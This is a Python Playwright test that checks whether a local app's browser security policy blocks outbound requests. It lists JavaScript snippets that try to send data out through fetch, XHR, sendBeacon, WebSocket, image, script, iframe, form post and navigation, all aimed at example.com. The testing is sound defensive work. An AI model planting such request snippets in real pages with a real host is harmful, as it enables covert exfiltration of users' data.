"""Try to send data out of the running local app, and check that the browser stops it.

Start the app first, then:  pip install playwright && playwright install chromium
                            python tests/test_egress.py
Set CHROME to use an installed browser. Every attempt goes to example.com with no real data.
"""
import os
import sys
from playwright.sync_api import sync_playwright

APP = os.environ.get("APP", "http://localhost:8765/")
HOST = "example.com"

ATTEMPTS = {
    "fetch": "fetch('https://example.com/?fetch').catch(() => {})",
    "XMLHttpRequest": "(() => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.com/?xhr'); x.onerror = () => {}; x.send(); })()",
    "sendBeacon": "navigator.sendBeacon('https://example.com/?beacon', 'x')",
    "WebSocket": "(() => { try { new WebSocket('wss://example.com/?ws'); } catch {} })()",
    "EventSource": "(() => { try { new EventSource('https://example.com/?es'); } catch {} })()",
    "image": "(() => { new Image().src = 'https://example.com/?img'; })()",
    "script": "(() => { const s = document.createElement('script'); s.src = 'https://example.com/?js'; document.head.append(s); })()",
    "stylesheet": "(() => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 'https://example.com/?css'; document.head.append(l); })()",
    "iframe": "(() => { const f = document.createElement('iframe'); f.src = 'https://example.com/?frame'; document.body.append(f); })()",
    "form post": "(() => { const f = document.createElement('form'); f.method = 'POST'; f.action = 'https://example.com/?form'; document.body.append(f); f.submit(); })()",
}
# A page rule cannot stop the page from navigating. Reported, not counted as a failure.
KNOWN_GAPS = {"page navigation": "location.href = 'https://example.com/?nav'"}


def attempt(browser, code):
    """Return (left, reported): did a request leave, and did the browser report a policy violation."""
    page = browser.new_page()
    left = []

    def stop(route):
        left.append(route.request.url)
        route.abort()

    page.route(f"**://{HOST}/**", stop)
    page.on("websocket", lambda ws: left.append(ws.url))
    page.goto(APP)
    page.wait_for_load_state("networkidle")
    page.evaluate("() => { window.__v = []; document.addEventListener('securitypolicyviolation', e => window.__v.push(e.effectiveDirective)); }")
    page.evaluate(f"() => {{ {code}; }}")
    page.wait_for_timeout(600)
    try:
        reported = page.evaluate("() => window.__v || []")
    except Exception:
        reported = []
    page.close()
    return bool(left), sorted(set(reported))


def main():
    failed = False
    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=os.environ.get("CHROME"))
        for name, code in ATTEMPTS.items():
            _, reported = attempt(browser, code)
            blocked = bool(reported)
            failed |= not blocked
            print(f"{'BLOCKED' if blocked else 'NOT BLOCKED':12} {name:16} {', '.join(reported)}")
        for name, code in KNOWN_GAPS.items():
            left, _ = attempt(browser, code)
            print(f"{'KNOWN GAP' if left else 'no request':12} {name}")
        browser.close()
    sys.exit(failed)


if __name__ == "__main__":
    main()
